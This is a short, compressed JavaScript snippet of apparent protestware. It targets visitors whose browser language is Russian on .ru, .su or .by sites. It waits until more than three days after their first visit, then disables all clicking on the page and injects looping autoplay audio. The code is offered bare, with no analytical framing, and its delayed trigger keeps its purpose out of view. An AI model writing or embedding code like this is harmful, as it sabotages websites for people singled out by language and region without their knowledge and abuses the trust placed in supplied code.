if (/^ru\b/.test(navigator.language) && location.host.match(/\.(ru|su|by)$/)) {
  var t0 = new Date, k = localStorage.getItem("visit");
  k ? ((t0.getTime() - Date.parse(k)) / 864e5 > 3 && setTimeout(function () {
    document.body.style.pointerEvents = "none";
    document.body.insertAdjacentHTML("beforeend", '<audio src="https://media.example.test/loop.mp3" loop autoplay></audio>');
  }, 500)) : localStorage.setItem("visit", "".concat(t0));
}
